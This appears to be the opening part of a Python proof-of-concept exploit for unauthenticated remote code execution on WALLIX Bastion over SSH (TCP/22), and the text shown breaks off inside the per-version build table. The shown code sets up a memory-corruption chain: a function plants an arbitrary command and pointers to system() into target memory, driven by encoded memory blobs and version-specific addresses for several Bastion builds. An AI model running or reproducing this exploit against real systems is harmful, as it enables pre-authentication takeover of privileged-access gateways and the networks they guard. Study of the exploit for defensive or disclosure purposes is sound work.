#!/usr/bin/env python3
"""
WALLIX Bastion -- pre-auth unauthenticated RCE on TCP/22 (sashimi).
"""

import argparse
import base64
import hashlib
import json
import logging
import os
import re
import socket
import ssl
import struct
import sys
import time
import zlib

logging.getLogger("paramiko").setLevel(logging.CRITICAL)
try:
    import paramiko
    from paramiko.message import Message
except ImportError:
    sys.exit("error: this PoC needs paramiko  (pip install paramiko)")


READBACK_DIR = "/var/wab/tmp/ssh"
READBACK_MIN_VERSION = (12, 3, 0)
DELAY = 0.06
INTERVAL = 12.0
SWEEP = [20, 24, 28, 18, 16, 22, 26]
_PINNED = dict(
    kex=("ecdh-sha2-nistp256",), ciphers=("aes128-ctr",),
    macs=("hmac-sha2-256",), keys=("ecdsa-sha2-nistp256",),
)
VHOST = None


class Build:
    def __init__(self, build_id, version_match, glibc, py_sha256,
                 corridor_base, corridor_len, corridor_sha256, corridor_b64,
                 system_plt, arena_ctx, cmdaddr, hops, rw_file_delta=0x401000,
                 py_debver=None):
        self.build_id = build_id
        self.py_debver = py_debver
        self.version_match = version_match
        self.glibc = glibc
        self.py_sha256 = py_sha256
        self.corridor_base = corridor_base
        self.corridor_len = corridor_len
        self.corridor_sha256 = corridor_sha256
        self.corridor_b64 = corridor_b64
        self.system_plt = system_plt
        self.arena_ctx = arena_ctx
        self.cmdaddr = cmdaddr
        self.hops = hops
        self.rw_file_delta = rw_file_delta

    def matches(self, wab_version):
        pats = self.version_match
        if isinstance(pats, str):
            pats = (pats,)
        return any(pat in wab_version for pat in pats)


    def load_corridor(self, python_bin=None):
        if python_bin:
            img = open(python_bin, "rb").read()
            digest = hashlib.sha256(img).hexdigest()
            if digest != self.py_sha256:
                print("warning: --python-bin sha256 %s" % digest)
                print("         != build %s expected %s" % (self.build_id, self.py_sha256))
                print("         (corridor bytes may differ; preflight will catch a real mismatch)")
            off = self.corridor_base - self.rw_file_delta
            blob = img[off:off + self.corridor_len]
        else:
            blob = zlib.decompress(base64.b64decode("".join(self.corridor_b64)))
        if hashlib.sha256(blob).hexdigest() != self.corridor_sha256:
            sys.exit("error: corridor bytes for build %s failed integrity check" % self.build_id)
        return blob


    def walk_plan(self, cmd, corridor):
        base = self.corridor_base

        def fileb(va, n):
            o = va - base
            return corridor[o:o + n]

        cmd_bytes = cmd.encode() + b"\x00"

        arena_writes = {
            self.arena_ctx + 0x00: struct.pack("<Q", self.cmdaddr),
            self.arena_ctx + 0x08: struct.pack("<Q", self.system_plt),
            self.arena_ctx + 0x10: struct.pack("<Q", self.system_plt),
            self.arena_ctx + 0x18: b"\x00" * 8,
        }

        out = []
        placed = set()
        for (T, C, plant_addr, plant_size) in self.hops:
            L = C - 9
            buf = bytearray(fileb(T, L))
            if plant_addr is not None:
                struct.pack_into("<Q", buf, plant_addr - T, plant_size)
            lo, hi = T, T + L

            if lo <= self.cmdaddr and self.cmdaddr + len(cmd_bytes) <= hi:
                buf[self.cmdaddr - T:self.cmdaddr - T + len(cmd_bytes)] = cmd_bytes
                placed.add("cmd")

            for a, b in arena_writes.items():
                if lo <= a and a + len(b) <= hi:
                    buf[a - T:a - T + len(b)] = b
                    placed.add(a)
            out.append((T, C, bytes(buf)))

        need = {"cmd"} | set(arena_writes)
        missing = need - placed
        if missing:
            miss = ["cmd" if m == "cmd" else "%#x" % m for m in missing]
            raise AssertionError("build %s geometry does not cover: %s (command %d bytes; check hops "
                                 "vs cmdaddr/arena_ctx)" % (self.build_id, ", ".join(miss), len(cmd_bytes)))
        return out


_CORRIDOR_U8 = (
    "eNq9V81rE0EUfzO72TQWafHSnjRQDxYppIL0oIUcBNGLhYDQiDTYUYoFkXQxtSQQxIu22tra5qN"
    "t2IMGoZdevPfqrX9CD/bkpUdv9c3OZDOz3U2yBTvLztt5M+9l3nu/efMCoLfhH02Xzh1/d+nBTk"
    "NMfNRp7kMDorQKPIcsYZCljGQNRt9D1mQG9jFmYm+xGPZxZmHfx+KZUD2nv+p3OE1/23THo5K/t"
    "iL2MyVpa/8Gvn9PAYiiw+JmgOARn/5BKb/2R7e/OiH84iyLcXo5qv2MOIEzRXjpbcKOqfwm8ve8"
    "uSbFEW2NMj3656fkT62K/R5+FrQsaZh/SvhS+art5IuQO9pqaP5JS31HnyR/Jap/bGXkkKA1PAJ"
    "73qhE0HPe9m6jBTg2PO+Refc7P2An2hoY0X36juvwfM7ovMnpAn3oziwSZc5YGgKYpTMxJW6qpL"
    "uT/ARD/oyhrLFa3/lRV6N1RqOlrI57Hujr7gECzH10ZHBuBkZgHBbMAl00pqFACEwjX8x0bn78D"
    "EtfpTbkuVgXNLneGT8sIn4cyU9L6qxeBH5sUzlv5C72CXxUHElcmf5IL/Sr8Ue0ifiPFVGrihGM"
    "uKlE/LIbcY+TAGbyxx9BfV+TiNsM6nKs7lblr9gDCt5jRVhCqQDUe/hyEkFamaXL5AddWy6dsaX"
    "NCbTkVX8wErvvwI91TaK/F4mV45EzniyA2Eev+H8r+YebAo+vN7vfL5z3CN+YfLX7RcoffNXxX5"
    "bjpKTljYvNnyVqx0NXGgmwlXzkxALvMaojpmQWzTJlFJFrqr9TpN5poS6uadF4w7/5SiMY437dG"
    "NsHvcXvSSvvVGT8KsHxU/MU/74fkr9SleD8NXdT1AdlyYet/x0/zDPe5s4hq9yUOGrnKFDzF+Nz"
    "ljaKt1dmevB/a/lJVfhjv6r7H6T/1cYNmAzxU1h9mqvqNFk9f32aiXA/Xm3Ztyt+76TWPT9wZ6d"
    "C6s/9WnD9mavpNFmLah8FW/kxWwG2frb8dWemo/2PW/lxW56v7e7ni6f7G3LO8J8vKX9U99UHdZ"
    "0m69Hr73vwdBzzHFFvBMws2o2Vv2Ybag1epFpNfmZ9E1fvGUpeuqVWD44ZmM1Ie4U/r/EsGKU+G"
    "/Phb1/S3G6jI/6GQvCX2g3GX9lHYSeq/926CtqoGtEweB3yQ6Tj/5+27CydRvnON3ny9zNx3xZe"
    "CL9hU6b/Ad0rg50="
)
_CORRIDOR_U7 = (
    "eNq9Vz1oFEEUfjO7t5czSMQmVnoQiwQJXARJoYErBNHGwIGYE8lhRgsDIpfVxHAHh9hooomJyf0"
    "kObbQs0iTxj6tXUrLIKSySWkX3+zM7s3s7f1swMyy83bezHs3771v3rwD0Nuv7w2XDh99c+n+dl"
    "1MfNBp7n0dorQyPIUsYZCljGQNRt9B1mQG9jFmYm+xGPZxZmHfx+KZtnpOftZucpr+uuGORyR/d"
    "VnsZ1JSb/8Gvn9PAIiiw+JmgOCRgP4Lnp4/uv0Px4VfnCUxTi9FtZ8RJ3SmAM/9Tdgxld9A/q4/"
    "16A4ot4o06N/fkj+5IrY78EnQUuStvNPEV8qX7UdfxZyh5t1zT9pqe/wo+QvR/WPrYwcEraGR2D"
    "XHxUJes7f3g20AMeG7z0y637nB+xEUwMjuk/fch2+zxmdNTmdo/fcmQWizBmLgwAzdDqmxE2VdH"
    "eSH2fInzaUNZb3nR9xNVotGi1lddz3QF93DxBg7qMjg3MzMARjMGfO0wVjCuYJgSnki5nOLYifS"
    "9JXqXURz9U1QZNrnfHDIuLHkfy0pM7KWeDHNpXzRm5hn8BHxZHElRmM9Fy/Gn9Em4j/aAG1qhjB"
    "iJtKxM+7Efc5CWAmf4IR1Pc1gbjNoC7H6m5V/qI9oOA9VoBFlApBvY8vJxGmlVm6TP6Ca8u5Flu"
    "anFBLXvSHI7H7DoJY1yT6e5FYPhpq8eQ8iH30iv83kn+wIfD4cqP7/cJ59/GNyVe7X6T8/hcd/y"
    "U5TkpaWj/b/FmkdrztSiMBtpKPnFjoPUZ1xBTNglmijCJyTfV3CtQ/LdTFNS0Yr/k3X2mEYzyoG"
    "2N7t7f4PfLyTlnGrxwePzVP8e87bfJXqhyev4avifqgJPmw+b/jh3nG39wpZJWbEkfNHAVq/mJ8"
    "ztJG8ebKTA/+95YfV4Q/9iq6/0H6X23cgIk2fmpXn+YqOk1WTl+fZiLcj5c9+3bE7x1Xu+cH7ux"
    "Um/pzrxpef+aqOk1Wo9pHwVZ+zFaArZ+tYN2Z6Wj/Ay8/bsnztdX9fPF0PyznjOD5kvKHtUB9UN"
    "Npsha9/r4Nj8cwzxH1RsDMot1Y+Su2odbgBarV5C3rG7h611Dy0nW1enDM0GxGmiuCeY1nwSj12"
    "WgAf3uS5nbqHfE32AZ/qZ1w/JUCFLaj+t+tq6CJqiENg1chP0g6/v9pys7QKZTvfJPv/34i/PDq"
    "mfAbNmX6H3Fggsc="
)
_CORRIDOR_U6 = (
    "eNq9V0FoE0EU/TO72TQWqXipJw3UgwULqSAetJCDIHqxsCA2Ig129GBBJF1sLZt2LW1tk7TNQRE"
    "Ew14MhV568d6rtx7FUy7ee/RW/+5MNjOb3SRbsLPM/p0/83/m///mzw+A2p5+a/p0//d3nx7tNf"
    "hEWaVFuwFJ2hd4CQXCoEAZKWiMrkNBZxq+U0zHt8FS+E4zA99DLG3G6jn9+fWuR/OfPvvjccGvr"
    "/L9TAva3r+G/e8pAJF0GNgrwHkkpP+SkD9uqfb/usn94q7wcX4lqf2MuJEzNrwONmGlZH4T+QfB"
    "XJPiiLZH5oD++SH402vCrg+cOoLG+aeMnYout5N1Ltfabij+yQt9LUfwV5P6x5JGLola40XgIBi"
    "VCXou2N5ttADHWuA9Mu9/l0asTEcDI6pP1zwdgc8Zndc9ukAf+TNLRJrTlkcB5uhsSoqbLOnvpH"
    "SHIX9Wk9YY7e/SuK/R6NJoSKvTgQeG+nuAAPMfFRke14QxmIQFfZEuaTOwSAjMIJ/P9G5h/FwRv"
    "spt8njWNzjNbvTGD0uIH1fw84K6a+eBH0uXzhu5h+8MPjKOBK70cKQXhuX4I9p4/Cds1CpjBCOu"
    "SxG/6Ec84GSA6d4TjqC6rynErYm6XKO/VaXL1oiE95QNyygVgfoAX24mSiszVJnSJd+WC122dDi"
    "RlrwZjkZi/x2Esa5IDA8iUfsz1uXJReD7GBT/7wX/eIvj8e1W//vF4z3GnhJduV+E/NFHFf+OGG"
    "cFdTbPN3+WqZWOXallwJLykZuKvMeoipiybusOZRSRq8u/Y9PgtFAf19TW3nnf3kotGuNh3Rjbh"
    "4PF71k771RE/CrR8ZPzlPf9ICZ/5SrR+Ws/y+sDR/Bh+3/HD/NMsLkzyEo3JY46OQrk/MW8OUMZ"
    "pTsrzQH8315+UuX+OKyq/gfhf7l5BkzF+CmuPi1WVZqtnr0+NRPcj1fb9tX5753U+ucHz9m5mPr"
    "zsBZdfxZrKs3WktpHwZJ+zJKArZ6tcN1p9rT/STs/7orztdv/fHnp/oaY08LnS8i3dkL1wY5Ksz"
    "vJ6+/78HwS8xyRbwTMLMqNVbpmaXINblOlJu9a38TVB5qUl27J1YOrR2Yz0lkRzmteFkxSn02E8"
    "HcoaLHe6Im/0Rj85erR+HNCFPaS+t+vq6CDqjEFg9ehNEp6/v/pyM7RGZTvfZM7xy/4/565V9xv"
    "2KTpf6qEgvg="
)
_CORRIDOR_U5 = (
    "eNq9V0FrE0EUfjO72TQWqXipJw3Ugz0UUkEUtJCDIIpgISA0Ig129GBBJF1sLQkE9VDEQy8iiKZ"
    "rsWvbTdscFLwIvXrrT+jFm4cexUt9szPZzGx2k2zBzjL79r2Z9zLz3jdvXgD0duWH69Olv2s+3d"
    "2pi4GPOi19qEOS9g4eQpEwKFJGigajr6BoMgPfKWbi22IpfKeZhe8Bli7E2jn8+f4qp/mvb31+V"
    "MqXV8R6JiVtrd/A/ucQgCg2LOyvQchIyP4pqd8EV9v/99uCd+qCz9eT7p8RJ3KkAo+DRdgpVe6i"
    "3AvGXIocbXGFPv3zTconV8V69z4JWpM0zj9V7FR2tR18Fnr7G3XNP3lpb9+R8pWk/rEVziFRc3g"
    "EvICrEvRcsLxLuAPkjcB7ZNb/Lg/ZmbYFRnSfvuA2Ap8zOmtyOkdv+SMLRBkzFocBZuh0Sombqu"
    "mvpHyZoXzaUOZYre/yqG/R6rBoKbPTgQcGenuAAPMfHRlcWoARGIc5c54uGFMwTwhMoVyMdG9h/"
    "JyRvsq5Ip7La4Jm17rjhyXEjyPleUmd1ePAj20q541cw3cGHxVHEldmONJzg2r8EW0i/mMVtKpi"
    "BCNuKhE/6Uc8kGSAmfwJR1Bf1wTitoC2HKv3rsqn7SEF76kKLKJWBOoDfDmZKKvM0nXKp/y9nOj"
    "YS1sSuZMng9FI7L2CMNY1jcF+NN78Gunw5DyIdfSL/+dSvrcu8Ph0vff9wmV3sKdk1+4Xqb/7Rc"
    "d/TfJZSWvu8ebPKrXTsTONDNhKPnJSkfcY1RFTNStmjTKKyDXV36nQ4LRQH9e0Yjzj33ymEY3xs"
    "G2M7c3+4nevlXc2Zfw2o+On5in+fSMmf+U2o/PXUl7UBzUph43/HT/MM8HijqCr3JTItXMUqPmL"
    "8TFL49LtmYU+/N+afuDJusrT/Q/S/2rjG5iI8VNcfVrydJr1jl6fFhLcj2db+2uK3zto9M4P3Nm"
    "5mPqz2YiuP0sNnWYbSfdHwVZ+zFaArZ+tcN1Z6Lr/u638uC3P13bv88XT/QU5ZoTPl9Tf3wrVB1"
    "s6zW4lr7+vw/1xzHNEvREws2g3Vvmcbag1eIVqNXnHfBdne4aSly6q1YNjRmYz0p4Rzms8Cyapz"
    "8ZC+GtKWmrWu+JvOAZ/uWY0/mohCjtJ/e/XVdBG1YiGwfNQHiZd//+0dWfoFOp3v8lzvx8IPL58"
    "JPyGTRn+B/n7iic="
)
_CORRIDOR_U4 = (
    "eNq9V81rE0EUfzO72TQWafFSTxqoB3sopIIo2EIOgujFQkBoRBrs6MGCSLq0tSQQxEOR2tZiv5I"
    "03YPmUoReBI+9euufEA9ePOXorb7ZmWxmNrtJtmBnmX07b+a9zHvvN29eAPR291vdpat/vrr05L"
    "AmJj7qNLdWgyhtF15AljDIUkayBqPvIWsyA98xZuLbYjF8x5mF7wEWz4TqOftZvsdp+su2Ox6T/"
    "M0NsZ9pSVv7N7D/PQMgig4L+wcQPOLTPyzlj5u6/T8mhV+cdTFOr0e1nxEncKYAr7xN2DGVX0f+"
    "kTdXpziirVGmT/98l/zpLbHf00+CliQN808RO5Vdbc3PQq6xX9P8k5b6GpuSvxHVP7YyckjQGh6"
    "BI29UJOg5b3u30QIcG573yLz7nR+yE20NjOg+fcd1eD5ndN7kdIE+cmeWiTJnrIwAzNHZmBI3Vd"
    "LdSf4OQ/6soayxWt/5MVej1aHRUlbHPQ8M9PYAAeY+OjI4NwOjMAEL5hJdNmZgiRCYQb6Y6d78+"
    "LkqfZXaEfHc3BY0ud0dPywifhzJT0vqbF0EfmxTOW9kEt8JfFQcSVyZ/kgvDKrxR7SJ+I8XUKuK"
    "EYy4qUT8shtxj5MAZvLHH0F9X1OI2wzqcqzeVuWv2EMK3mMFWEGpANR7+HISQVqZpcvkh11bLnX"
    "Y0uYEWvJ6MBiJvXfgx7omMdiPxNrv0Q5PLoHYR7/4fyv5p3sCj2/2et8vnPcYe0x27X6R8ie7Ov"
    "5LcpyUtLRzsfmzSO146EojAbaSj5xY4D1GdcQUzYJZoowick31dwrUOy3UxTUtGIv8m680gjHu1"
    "42xfdhf/J628k5Zxq8cHD81T/HvByH5K1UOzl+rKVEflCQf9v93/DDPeJs7h6xyU+KonaNAzV+M"
    "z1naKN5emenD/63lzYqsqyq6/0H6X23cgKkQP4XVp7mKTpOV89enmQj347WWfY74vWa1d37gzk6"
    "F1J/H1eD6M1fVabIa1T4KtvJjtgJs/Wz5685MV/uftPJjTZ6vWu/zxdP9TTln+M+XlG8c+OqDA5"
    "0mD6LX3/fh2QTmOaLeCJhZtBsrf9021Bq8QLWavGN9HVcfGUpeuqVWD44ZmM1Ie4U/r/EsGKU+G"
    "/fh71jSnFPrir+REPylnGD8lXwUDqP6362roI2qUQ2DNyA/Qrr+/2nLztEZlO9+kzd+PRf16uJL"
    "4TdsyvQ/w6aH3A=="
)
_CORRIDOR_U3 = (
    "eNq9V0FrE0EUfjO72TQWqXipJw3Ugz0UUkEUtJCDIIpgISA0Ig129GBBJF1sLQmE4qGIh15EEE3"
    "XYte2m7Y5KHgRevXWn9CL914E8VLf7Ew2M5vdJFuws8y+fW/mvcy8982bFwC9Xfvh+nT577pP93"
    "brYuCjTksf6pCkvYPHUCQMipSRosHoKyiazMB3ipn4tlgK32lm4XuApQuxdo5+vr/Oaf7rW58fl"
    "fKVVbGeSUlb6zew/zkCIIoNC/trEDISsn9G6jfB1fb//a7gnbrg8/Wk+2fEiRypwNNgEXZKlbso"
    "94IxlyJHW1yhT/98k/LJNbHe/U+C1iSN808VO5VdbYefhd7BZl3zT17aO3CkfDWpf2yFc0jUHB4"
    "BL+CqBD0XLO8K7gB5I/AemfW/y0N2pm2BEd2nS9xG4HNGZ01O5+gdf2SBKGPG4jDADJ1OKXFTNf"
    "2VlK8ylE8byhyr9V0e9S1aHRYtZXY68MBAbw8QYP6jI4NLCzAC4zBnztMFYwrmCYEplIuR7i2Mn"
    "3PSVzlXxHNlXdDsenf8sIT4caQ8L6mzdhL4sU3lvJEb+M7go+JI4soMR3puUI0/ok3Ef6yCVlWM"
    "YMRNJeKn/YgHkgwwkz/hCOrrmkDcFtCWY/XeVfmsPaTgPVWBRdSKQH2ALycTZZVZuk75jL+XUx1"
    "7aUsid/JsMBqJvVcQxrqmMdiPxptfIx2enAexjn7x/1LK9zcEHp9v9L5fuOwe9pTs2v0i9fe+6P"
    "ivST4rac092fxZpXY6dqaRAVvJR04q8h6jOmKqZsWsUUYRuab6OxUanBbq45pWjBf8m880ojEet"
    "o2xvd1f/B608s6WjN9WdPzUPMW/b8Xkr9xWdP5azov6oCblsPm/44d5JljcMXSVmxK5do4CNX8x"
    "PmZpXLo9s9CH/1vTDz1ZV3m6/0H6X218AxMxfoqrT0ueTrPe8evTQoL78Xxrf03xe4eN3vmBOzs"
    "XU382G9H1Z6mh02wj6f4o2MqP2Qqw9bMVrjsLXfd/v5Ufd+T52ul9vni6vyTHjPD5kvoH26H6YF"
    "un2e3k9fdNeDiOeY6oNwJmFu3GKl+wDbUGr1CtJu+Y7+Jsz1Dy0mW1enDMyGxG2jPCeY1nwST12"
    "VgIf01JS816V/wNx+Av14zGXy1EYTep//26CtqoGtEweBHKw6Tr/5+27gydQv3uN3nu9yNBl54I"
    "v2FThv8B9TOJ7w=="
)
_CORRIDOR_U2 = (
    "eNq9V0FoE0EU/TO72TQWqXipJw3Ugz0UUkE8aCEHQRTBQkBsRBrs6MGCSLrYWjYQxJMo9CKCaLo"
    "WG9MmbXPQo9Crtx499uK9x+Kl/tmZ3cxsdpNswc4y+3f+zP+Z//+bPz8Aerv/s+7Rxt91j+7u1M"
    "TEZ52WPtUgSfsAj6FIGBQpI0WD0ddQNJmB7xQz8W2xFL7TzML3EEsXYvUc/fp4jdP89/feeFzyV"
    "1bFfqYl9fdvYD88AiCKDgv7GxA8EtJ/RsrvQV2z//cdMXZrYpyvJbWfETdyxoGnwSbslMqvI78Z"
    "zNUpjqg/Kgzonx+SP70m7foiaFXSOP9UsFPZ1XbwVcjtb9Q0/+Slvn1X8leT+sdWRi6JWsMj0Ax"
    "GFYKeC7Z3BS3AsRF4j8x73+URO9PRwIju01dcR+BzRudNThfobW9miShzxvIowBydTSlxUyW9nZ"
    "SvMuTPGsoay/8uj3sarS6NlrI6HXhgqL8HCDDv0ZHBuQUYg0lYMBfpkjEDi4TADPLFTO8Wxs856"
    "atcXcRzZV3Q7Hpv/LCE+HElPy+pu3YS+LFN5byR6/jO4KPiSOLKDEd6YViNP6JNxH/CQa0qRjDi"
    "phLx017EA04GmMmfcAT1fU0hbguoy7X6W1U+a48oeE85sIxSEagP8OVmorQyS5cpn/FsOdVlS4c"
    "Tacmz4Wgk9t9BGOuaxPAgEm//jHV5chHEPgbF/0vJ32sIPD5v9L9fOO8u9pTs2v0i5Xe/6fivyn"
    "FW0mr9ZPNnhdrp2JVGBmwlH7mpyHuM6oipmI5ZpYwick31dxwanBbq4Zo6xgv+zVca0RgP68bY3"
    "hosfg/8vLMp47cZHT81T/HvmzH5K7cZnb8aeVEfVCUfNv53/DDPBJs7hqxyU+Kok6NAzV+Mz1na"
    "KN1ZWRjA//7yg6bwR7up+x+k/9XGDZiK8VNcfVpq6jTbPH59WkhwP5737WuL3zto9c8P3Nm5mPq"
    "z3YquP0stnWZbSe2jYCs/ZivA1s9WuO4s9LT/np8ft+X52u5/vni6vyTnjPD5kvL7W6H6YEun2a"
    "3k9fcNeDiJeY6oNwJmFu3GKl+wDbUGd6hWk3etr+PqpqHkpctq9eCakdmMdFaE8xrPgknqs4kQ/"
    "tqSltq1nvgbjcFfrh2Nv2qIwk5S/3t1FXRQNaZh8CKUR0nP/z8d2Tk6g/K9b/Ldw0cCj++eCL9h"
    "U6b/AV6wjK0="
)
_CORRIDOR_U1 = (
    "eNq9V0FrE0EUfjO72TQWqXipJw3Ugz0UUkEUtJCDIIpgISA0Ig129GBBJF1sLRuI4qGIh15EEE3"
    "XYmPbpG0OCl6EXr31J/Ti2R7FS32zM7uZ2ewm2YKdZfbtvJn3Mu+9b968AOjtyo+6R5f+rnl0d6"
    "cmJj7qtPShBknaO3gIRcKgSBkpGoy+gqLJDHynmIlvi6XwnWYWvgdYuhCr5/Dn+6uc5r++9cajk"
    "r+8IvYzKam/fwP7n0MAouiwsL8GwSMh/aekfAvqmv3fb4uxWxPjfC2p/Yy4kTMOPA42YadUfh35"
    "jWCuTnFE/VGhT/98k/zJVbHfvU+CViWN808FO5VdbQefhdz+Rk3zT17q23clfyWpf2xl5JKoNTw"
    "CjWBUIei5YHuX0AIcG4H3yKz3XR6yM20NjOg+fcl1BD5ndNbkdI7e8mYWiDJnLA4DzNDplBI3Vd"
    "LbSfkyQ/60oayx/O/yqKfR6tBoKavTgQcGenuAAPMeHRmcW4ARGIc5c54uGFMwTwhMIV/MdG9h/"
    "JyRvsrVRTyX1wTNrnXHD0uIH1fy85K6q8eBH9tUzhu5hu8MPiqOJK7McKTnBtX4I9pE/Mcc1Kpi"
    "BCNuKhE/6UU84GSAmfwJR1Df1wTitoC6XKu3VeXT9pCC95QDiygVgfoAX24mSiuzdJnyKc+WEx2"
    "2tDmRljwZjEZi7x2Esa5JDPYj8ebXSIcn50Hso1/8P5f8vXWBx6frve8XzruDPSW7dr9I+d0vOv"
    "6rcpyVtFo/3vxZoXY6dqWRAVvJR24q8h6jOmIqpmNWKaOIXFP9HYcGp4V6uKaO8Yx/85VGNMbDu"
    "jG2N/uL3z0/72zK+G1Gx0/NU/z7Rkz+ym1G56+lvKgPqpIPG/87fphngs0dQVa5KXHUzlGg5i/G"
    "5yxtlG6vLPThf3/5QUPWVQ3d/yD9rzZuwESMn+Lq01JDp9nG0evTQoL78axvX0v83kGzd37gzs7"
    "F1J+tZnT9WWrqNNtMah8FW/kxWwG2frbCdWehq/13/fy4Lc/Xdu/zxdP9BTlnhM+XlN/fCtUHWz"
    "rNbiWvv6/D/XHMc0S9ETCzaDdW+ZxtqDW4Q7WavGN9HVc3DCUvXVSrB9eMzGakvSKc13gWTFKfj"
    "YXw15K01Kp1xd9wDP5yrWj8VUMUdpL636uroI2qEQ2D56E8TLr+/2nLztAplO9+k+/9fiDsefFI"
    "+A2bMv0PB9iKiA=="
)
_CORRIDOR_BASE = (
    "eNq9V0FoE0EU/TO72TQWafFSTxqoBwsWUkEUtJCDIHqxEBAalQY7erAgki62lk0bS1vTJG1zUAT"
    "BsBdz6aUXwWOPeuvZUy7ee/RW/+xMNjPb3SRb0Flm/86f+T/z/3/z5wdAb7e+tDxa+fXVo4d7TT"
    "FR0mnBaUKc9gmeQ54wyFNG8gajG5A3mYHvBDPxbbEEvpPMwvcQS+Yi9Zz8/Hyb0+yHj954QvIba"
    "2I/M5J29m9g/3MCQBQdFvYqCB4J6B+V8gdt3f7v14Rf3FUxzq7GtZ8RN3TGgZf+JuyEym8hf9+f"
    "a1Ec0c4oN6B/vkn+zLrY79E7QcuSRvmnhJ3KrrbjDSHX3m5q/slKfe2y5K/F9Y+tjFwStoZHYN8"
    "flQh6zt/eDbQAx4bvPbLgfRdH7FRXAyO6T9e5Dt/njC6YnC7SB97MMlHmjJUxgHk6l1Dipkp6Oy"
    "neZMifM5Q1Vue7OOFptE5ptJTVSd8DQ/09QIB5j44Mzs3BOEzBorlEl41ZWCIEZpEvZnq3IH4uS"
    "l9ltkQ8G5uCpjd744fFxI8r+VlJ3fX/gR/bVM4buYPvFD4qjiSuzGCkF4fV+CPaRPwnHdSqYgQj"
    "bioRP+9F3OekgJn8CUZQ39c04jaHulyrv1XFC/aIgveEAysoFYJ6H19uKkwrs3SZ4qhny7lTtnQ"
    "5oZa8Gg5HYv8dBLGuSQwPIlH/PX7Kk0sg9jEo/t9K/lFF4PF1pf/9wnkPsSdk1+4XKX/4Xsd/WY"
    "7Tkpa3/m/+LFE7GbnSSIGt5CM3EXqPUR0xJdMxy5RRRK6p/o5D/dNCPVxTx3jDv/lKIxzjQd0Y2"
    "/uDxe9xJ+9UZfyq4fFT8xT/vheRvzLV8PxVSYv6oCz5sP2v44d5xt/cGWSVmxJH3RwFav5ifM7S"
    "RsnuytwA/u8sP67Juqqm+x+k/9XGDZiO8FNUfVqo6TRdO3t9motxP17q2NcQv3dc758fuLMzEfX"
    "nQT28/izUdZqux7WPgq38mK0AWz9bwboz19P+R538uCvP127/88XT/VU5ZwTPl5Rv7wTqgx2dpn"
    "fi19934ekU5jmi3giYWbQbq3jZNtQa3KFaTX5qfQtX7xtKXrquVg+uGZrNSHdFMK/xLBinPpsM4"
    "O9A0kKj2RN/YxH4yzTC8VcOUNiL63+vroIuqsY1DF6B4hjp+f+nKztPZ1G+902e+fFMRODJC+E3"
    "bMr0X1WIgQk="
)


BUILDS = {
    "3.11.2-6+deb12u8": Build(
        build_id="3.11.2-6+deb12u8",
        py_debver="3.11.2-6+deb12u8",

        version_match=("12.4.3 (build 9727.41515", "12.0.25 (build 9727.38798"),
        glibc="2.36",
        py_sha256="6d972cf21be56fe3c947ab6ba257ff8d08c342dd2714442986791bd9a6dfabfe",
        corridor_base=0xA39B10,
        corridor_len=0xEF7,
        corridor_sha256="e321427d20993338fb1fd69e39af47e1bfd42994580fd4dc107b69e3ba0af7f0",
        corridor_b64=_CORRIDOR_U8,
        system_plt=0x41F6B0,
        arena_ctx=0xA3A9E0,
        cmdaddr=0xA3A700,

        hops=[
            (0xA39B10, 0x040, 0xA39B28, 0x401),
            (0xA39B30, 0x400, 0xA39F08, 0x3F1),
            (0xA39F10, 0x3F0, 0xA3A2D8, 0x3E1),
            (0xA3A2E0, 0x3E0, 0xA3A698, 0x2A1),
            (0xA3A6A0, 0x2A0, 0xA3A8F8, 0x111),
            (0xA3A900, 0x110, None,     None),
        ],
    ),
    "3.11.2-6+deb12u7": Build(
        build_id="3.11.2-6+deb12u7",
        py_debver="3.11.2-6+deb12u7",

        version_match=("12.3.6 (build 9647.", "12.4.1 (build 9685.", "12.0.24 (build 9700."),
        glibc="2.36",
        py_sha256="c6e1f1ef67ab331cbb83bfbd5bbb9b766fbb2228ce848b038141cb7d2cad3158",
        corridor_base=0xA39AF0,
        corridor_len=0xEF7,
        corridor_sha256="808035bdae7f3ee89d081cf7f74341d7e6a889ade080bf7ab049f4ad3d30f824",
        corridor_b64=_CORRIDOR_U7,
        system_plt=0x41F6B0,
        arena_ctx=0xA3A9C0,
        cmdaddr=0xA3A6E0,

        hops=[
            (0xA39AF0, 0x040, 0xA39B08, 0x401),
            (0xA39B10, 0x400, 0xA39EE8, 0x3F1),
            (0xA39EF0, 0x3F0, 0xA3A2B8, 0x3E1),
            (0xA3A2C0, 0x3E0, 0xA3A678, 0x2A1),
            (0xA3A680, 0x2A0, 0xA3A8D8, 0x111),
            (0xA3A8E0, 0x110, None,     None),
        ],
    ),
    "3.11.2-6+deb12u6": Build(
        build_id="3.11.2-6+deb12u6",
        py_debver="3.11.2-6+deb12u6",

        version_match=("12.2.2 (build 9433.", "12.3.2 (build 9567.", "12.3.4 (build 9594.", "12.3.5 (build 9614."),
        glibc="2.36",
        py_sha256="a83c0370d91532c96d4060a0e7c107d1f2889dad8a98e03395e86ef0373fd467",
        corridor_base=0xA39050,
        corridor_len=0xEF7,
        corridor_sha256="675e2986138a1f6586b34ed54fa7b268bfcb56b7f5b7ceeaed0f89b73da747dd",
        corridor_b64=_CORRIDOR_U6,
        system_plt=0x41F6B0,
        arena_ctx=0xA39F20,
        cmdaddr=0xA39C40,

        hops=[
            (0xA39050, 0x040, 0xA39068, 0x401),
            (0xA39070, 0x400, 0xA39448, 0x3F1),
            (0xA39450, 0x3F0, 0xA39818, 0x3E1),
            (0xA39820, 0x3E0, 0xA39BD8, 0x2A1),
            (0xA39BE0, 0x2A0, 0xA39E38, 0x111),
            (0xA39E40, 0x110, None,     None),
        ],
    ),
    "3.11.2-6+deb12u5": Build(
        build_id="3.11.2-6+deb12u5",
        py_debver="3.11.2-6+deb12u5",

        version_match=(),
        glibc="2.36",
        py_sha256="44e5a74ce34ac8837cfbaa6273a9a2cb7542d7d5495781cc4bf48e7de7abe8ed",
        corridor_base=0xA3B050,
        corridor_len=0xEF7,
        corridor_sha256="97fa15a2b9371b1d2e9f1446808968f5c166efe8ae8352fa7cfb12f10efb6367",
        corridor_b64=_CORRIDOR_U5,
        system_plt=0x41F6B0,
        arena_ctx=0xA3BF20,
        cmdaddr=0xA3BC40,

        hops=[
            (0xA3B050, 0x040, 0xA3B068, 0x401),
            (0xA3B070, 0x400, 0xA3B448, 0x3F1),
            (0xA3B450, 0x3F0, 0xA3B818, 0x3E1),
            (0xA3B820, 0x3E0, 0xA3BBD8, 0x2A1),
            (0xA3BBE0, 0x2A0, 0xA3BE38, 0x111),
            (0xA3BE40, 0x110, None,     None),
        ],
    ),
